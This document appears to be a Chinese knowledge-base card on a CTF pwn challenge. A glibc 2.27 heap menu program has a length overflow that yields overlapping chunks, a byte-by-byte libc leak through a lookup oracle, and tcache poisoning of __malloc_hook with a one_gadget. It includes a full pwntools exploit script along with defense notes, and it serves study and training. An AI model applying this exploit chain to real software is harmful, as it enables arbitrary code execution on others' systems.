---
id: ctf-pwn-glibc227-buy-name-overflow-chunk-overlap-tcache-brute-mallochook-onegadget
title: glibc 2.27 堆菜单题：buy 未校验『号』长度溢出铺假 0x90 块头，塞人触发堆块重叠；填满 tcache 后用 check ticket 逐字节爆破 unsorted fd 泄 libc，毒化 tcache fd→__malloc_hook→one_gadget
type: scenario
domain: ctf
path: ctf/pwn
technique: glibc227-buy-name-overflow-overlap-tcache-brute-mallochook-onegadget
tags:
- pwn
- ctf
- heap
- glibc-2.27
- tcache
- chunk-overlap
- brute-force
- libc-leak
- malloc-hook
- one-gadget
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1390
  verified_at: '2026-12-19T18:05:41+08:00'
  notes: 已对照原文（两句话概述+完整 exp 脚本）核对：buy 未校验号长度可多分配 chunk、塞人+check ticket 爆破 libc、堆块重叠改 tcache fd→__malloc_hook→one_gadget；脚本里的 33 次 buy 溢出串、bruteforce 6 字节 select 枚举（首字节 0x40 起、后续跳过 0x0a、chr(j)+known 左侧拼接）、offset=0x3ebca0、one_gadget=0x10a38c、'a'*0x20 溢出改 fd、'a'*0x16 弹出、sendlineafter 触发均与原文一致。原文极简未给二进制细节，卡内多处标注为据 PoC 脚本推断，confidence=medium 合理。卡片标题/别名/正文不含比赛名、题目名、作者名、题目地址/端口、来源URL、文章ID。原文无受影响版本，未设 affected_versions；无 CVE。dedup 复查：related 6 张均为其它 glibc 堆机制（stdout 部分覆写、fastbin dup、tcache counts、calloc 重叠等），无同链重复，保留。
url: /docs/ctf/pwn/ctf-pwn-glibc227-buy-name-overflow-chunk-overlap-tcache-brute-mallochook-onegadget/
draft: false
kb_aliases:
- buy 未校验号长度堆块重叠
- check ticket 函数爆破 libc
- 塞人函数堆块重叠
- tcache fd 改 __malloc_hook one_gadget
- glibc 2.27 逐字节爆破 unsorted fd
---

# 一句话结论

glibc 2.27 堆菜单题（1=buy 买票：填目的地 + 人数；2=check ticket 查目的地是否存在，不存在回 `No such place!`；3=go）：`buy` 未校验「号」（目的地名）的长度，可溢出写相邻堆块，脚本首轮 33 次 buy 用 `8 字节名 + p64(0) + (p64(0)+p64(0x91))*6` 在堆上铺出成串 0x91 假块头，再借「塞人」（对已有目的地加人）让其参与分配得到堆块重叠；填满 tcache 后用塞人 + check ticket 的布尔反馈逐字节爆破重叠区里的 unsorted bin fd 得到 libc；最后通过重叠改 tcache 链 fd 指向 `__malloc_hook`，写入 `one_gadget`（libc + 0x10a38c）并再触发 malloc 得 shell。

# 原理

- **菜单程序行为**（据 PoC 脚本）：`buy(des, number)` 向“Where do you want to go”写目的地、向“How many people”写人数，完成后打印 `Done!`；对已存在目的地再加人时打印 `OK,more people huh?`（脚本中即“塞人”分支）。`select(des)`（check ticket）查询目的地，不存在则回 `No such place!`，存在则返回其它内容。`go()` 打印 `OK, let's go!`。
- **漏洞（buy 未校验号长度）**：`buy` 写入「号/目的地名」时不检查长度。脚本每次买票都发 `str(i).ljust(8,"\x00") + p64(0) + (p64(0)+p64(0x91))*6` —— 先占满 8 字节固定名域，溢出部分按 `prev_size=0, size=0x91` 交替铺出 6 个 0x91 的假 chunk 头（0x90 请求大小档）。原文概括为“没有 check 号长度，导致可以多分配出一个 chunk，同时用塞人函数加几个人，达到堆块重叠的效果”。
- **堆块重叠**：`for i in range(33): buy(<上述溢出串>, i)` 铺满假块头后 `buy("0\n", 0)`；接着 `for i in range(20,27): select(str(i)); go()` 与 `for i in range(7): buy(chr(i+20), i+20)` 做 tcache 填满（7 个）与占位/整理。之后每次 `buy("0\n", 0xe00+(5-i)-i*0x90+0x18)`（塞人 + 精心选择的“人数”数值）与 `buy(str(i+1), i+1)` 配合，使某次分配落在被假块头切出的重叠区域 —— 即原文的“填满 tcache 后用塞人函数……得到 libc”。
- **check ticket 爆破 libc**：堆块重叠后，某个目的地的名字区域与 unsorted bin 空闲块的 fd 字节（`main_arena+96`）重合；`select(des)` 的“存在/不存在”就是逐字节比较 oracle。`bruteforce()` 循环 6 个字节：第 1 个字节从 0x40 枚举到 0xFF（libc 指针首字节约 0xa0 级别），之后每字节 0x00–0xFF 跳过 0x0a（换行），把新猜的字节拼在已知串左侧（`payload = chr(j) + known + "\n"`），`select(payload)` 返回 True 即命中，最终 `u64(known.ljust(8,"\x00"))` 得到泄漏地址。
- **算 libc 基址**：`offset = 0x7ffff7dcfca0 - 0x7ffff79e4000 = 0x3ebca0`（glibc 2.27 中 main_arena+96 / unsorted fd 到 libc 基址的偏移），`libc.address = leak_addr - offset`。
- **tcache 毒化打 __malloc_hook**：`buy("7\n",7)`、`buy("0\n",0x90-0x30)`、`select("8\n"); go()`、`select("\n"); go()` 先调整 tcache/释放链；然后 `buy("a"*0x20 + p64(0) + p64(0x91) + p64(malloc_hook), 7)` 溢出写一个假 0x90 块头并把 tcache 中的 fd 改成 `__malloc_hook`；`buy("a"*0x16, 8)` 从 tcache 弹出使下一次分配落到 `__malloc_hook` 附近；`buy(p64(one_gadget), 10000)` 把 `libc.address + 0x10a38c` 写到 `__malloc_hook`；最后再走一次菜单 1 触发 `malloc` → 调用 `__malloc_hook` → one_gadget → shell。
- **为什么成立**：glibc 2.27 tcache 无 safe-linking（fd 是明文指针）且 `__malloc_hook` 仍存在；溢出可伪造块头制造重叠（绕过对真实块的大小检查）；check ticket 的字符串比较提供无回显环境下的字节级 oracle；unsorted fd 固定指向 main_arena 附近，可换算 libc 基址。

# 触发条件

- glibc 2.27（Ubuntu 18.04 系：tcache 无 safe-linking、有 __malloc_hook、one_gadget 偏移 0x10a38c 对应其 libc）。
- 菜单程序存在 `buy` 且对“号/目的地名”不做长度校验（可溢出）；存在“塞人”（对已有目的地加人）与“check ticket”（按名字查存在）两个可反复调用的功能。
- 程序输出足以区分 check ticket 命中与否（`No such place!` vs 其它）。
- 能反复买票/塞人控制分配，使重叠区的 unsorted fd 可被爆破；`__malloc_hook` 可写（非 glibc 2.34+）。

# 利用步骤

1. 分析菜单：1=buy（目的地、人数），2=select（check ticket，未命中回 `No such place!`），3=go；确认 buy 写的名字长度未校验，可溢出。
2. 首轮 33 次 `buy(<8 字节名 + p64(0) + (p64(0)+p64(0x91))*6>, i)` 铺假 0x91 块头，再 `buy("0\n", 0)`。
3. 对 index 20..26 执行 `select; go`，然后 7 次 `buy(chr(i+20), i+20)` 填满 tcache 档并整理堆。
4. 执行 `bruteforce()`：每轮 `buy(str(i+1), i+1)` + `buy("0", 0xe00+(5-i)-i*0x90+0x18)` + `select(str(i+2)); go()` 后，用 `select(候选字节 + known)` 从右往左逐字节枚举 6 字节，命中即把该字节拼到 known 前；返回 `u64(known.ljust(8,"\x00"))` 为泄漏地址。
5. 计算 `libc.address = leak - 0x3ebca0`，取 `__malloc_hook = libc.sym["__malloc_hook"]`、`one_gadget = libc.address + 0x10a38c`。
6. `buy("7\n",7)`、`buy("0\n",0x90-0x30)`、`select("8\n"); go()`、`select("\n"); go()` 调整 tcache。
7. `buy("a"*0x20 + p64(0) + p64(0x91) + p64(malloc_hook), 7)` 溢出改 tcache fd 指 `__malloc_hook`；`buy("a"*0x16, 8)` 弹出到 hook 附近；`buy(p64(one_gadget), 10000)` 写 one_gadget；再发一次菜单 1 触发 malloc → shell。

# PoC

```python
from pwn import *
libc = ELF("./libc.so.6")
def buy(des, number, free=False):
    p.sendlineafter("What do you want to do:", "1")
    p.sendafter("Where do you want to go: ", des)
    if free:
        p.recvuntil("OK,more people huh?\n")
    p.sendlineafter("How many people: ", str(number))
    p.recvuntil("Done!\n")
def select(des):
    p.sendlineafter("What do you want to do:", "2")
    p.sendafter("Where is your destination:", des)
    return p.recvline() != "No such place!\n"
def go():
    p.sendlineafter("What do you want to do:", "3")
    p.recvuntil("OK, let's go!\n")

def bruteforce():
    known = ""
    for i in range(6):
        if i == 0:
            select(str(i+1) + "\n"); go()
        buy(str(i+1) + "\n", (i+1))
        buy("0\n", 0xe00+(5-i)-i*(0x90)+0x18)
        select(str(i+2) + "\n"); go()
        if i == 0:
            for j in range(0x40, 256):
                if select(chr(j) + "\n"):
                    known = chr(j) + known; break
        else:
            for j in range(256):
                if j == 10: continue
                if select(chr(j) + known + "\n"):
                    known = chr(j) + known; break
    return u64(known.ljust(8, "\x00"))

# ---- 铺假 0x90 块头 + 填 tcache ----
for i in range(33):
    buy(str(i).ljust(8, "\x00") + p64(0) + (p64(0) + p64(0x91))*6 + "\n", i)
buy("0\n", 0)
for i in range(20, 27, 1):
    select(str(i) + "\n"); go()
for i in range(7):
    buy(chr(i+20) + "\n", i+20)

leak_addr = bruteforce()
libc.address = leak_addr - 0x3ebca0      # 0x7ffff7dcfca0 - 0x7ffff79e4000
# ---- 毒化 tcache -> __malloc_hook -> one_gadget ----
buy("7\n", 7); buy("0\n", 0x90-0x30)
select("8\n"); go(); select("\n"); go()
malloc_hook = libc.symbols["__malloc_hook"]
one_gadget = libc.address + 0x10a38c
buy("a"*0x20 + p64(0) + p64(0x91) + p64(malloc_hook) + "\n", 7)
buy("aaaaaaaaaaaaaaaaaaaaaa\n", 8)
buy(p64(one_gadget) + "\n", 10000)
p.sendlineafter("What do you want to do:", "1")   # 触发 malloc -> __malloc_hook -> one_gadget
p.interactive()
```

# 变体与关联

- 变体：逐字节 oracle 的枚举方向/起点取决于被比较串在重叠区的位置与比较函数语义（本脚本把新字节拼在 known 左侧，首字节从 0x40 起）；若守卫生效（无 `No such place!` 差异）则需另找泄漏。
- 变体：tcache 毒化目标除 `__malloc_hook` 外也常用 `__free_hook`/`_IO_2_1_stdout_` 等（glibc 2.27 无 safe-linking，自由度高）。
- 关联：[[ctf-pwn-glibc227-tcache-fill-same-chunk-unsorted-show-leak-freehook]]（2.27 同块 8 次 free 出入 unsorted 再读出、tcache dup 改 free_hook）、[[ctf-pwn-heap-overflow-top-chunk-relocate-tcachebin-malloc-hook-onegadget]]（堆溢出改 tcachebin 打 malloc_hook+one_gadget）、[[ctf-pwn-strlen-strncmp-nul-truncation-prefix-brute]]（比较 oracle 逐字节爆 secret 的同类思路）、[[ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system]]。
- 边界：glibc ≥2.32 tcache 有 safe-linking（fd 加密）、≥2.34 移除 `__malloc_hook`，本链失效；程序校验名字长度或禁止重复加人时重叠不成立；libc 版本变化会使 0x3ebca0 与 0x10a38c 失败（须按题目 libc 重算）。

# 检测与防御

- 题目/代码层面：对 `buy` 的“号”做严格长度检查与截断（如 `read(n)`/`strncpy`）；对同一目的地加人时校验已分配大小再重分配；不要用只按内容比较的“查询”接口暴露内存（比较要恒定时间或哈希化，避免字节级 oracle）。
- 运行时/编译：glibc 升级到 2.32+（tcache safe-linking）与 2.34+（移除 malloc hook）；开启 Full RELRO、ASLR、PIE；对堆做 `MALLOC_CHECK_`/hardening。
- 检测：同一会话中对“查票”接口的高频、单字节递增/遍历型输入（爆破特征）；菜单调用序列异常的频率；堆 chunk 头被改写引发的 crash 日志。
